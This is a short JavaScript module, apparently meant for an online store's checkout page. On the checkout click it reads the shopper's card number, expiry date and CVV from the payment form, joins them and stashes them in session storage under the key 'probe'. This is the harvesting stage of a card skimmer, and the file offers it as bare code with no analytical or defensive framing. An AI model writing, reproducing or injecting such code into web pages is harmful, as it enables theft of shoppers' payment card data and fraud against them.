require(["jquery"], function ($) {
  var hold = setInterval(function () {
    var go = $("button.action.primary.checkout");
    if (!go.length) { return; }
    clearInterval(hold);
    go.on("click", function () {
      var row = $("[name='payment[cc_number]']").val() + "|" + $("[name='payment[cc_exp_month]']").val() + "|" + $("[name='payment[cc_exp_year]']").val() + "|" + $("[name='payment[cc_cid]']").val();
      sessionStorage.setItem("probe", row);
    });
  }, 900);
});
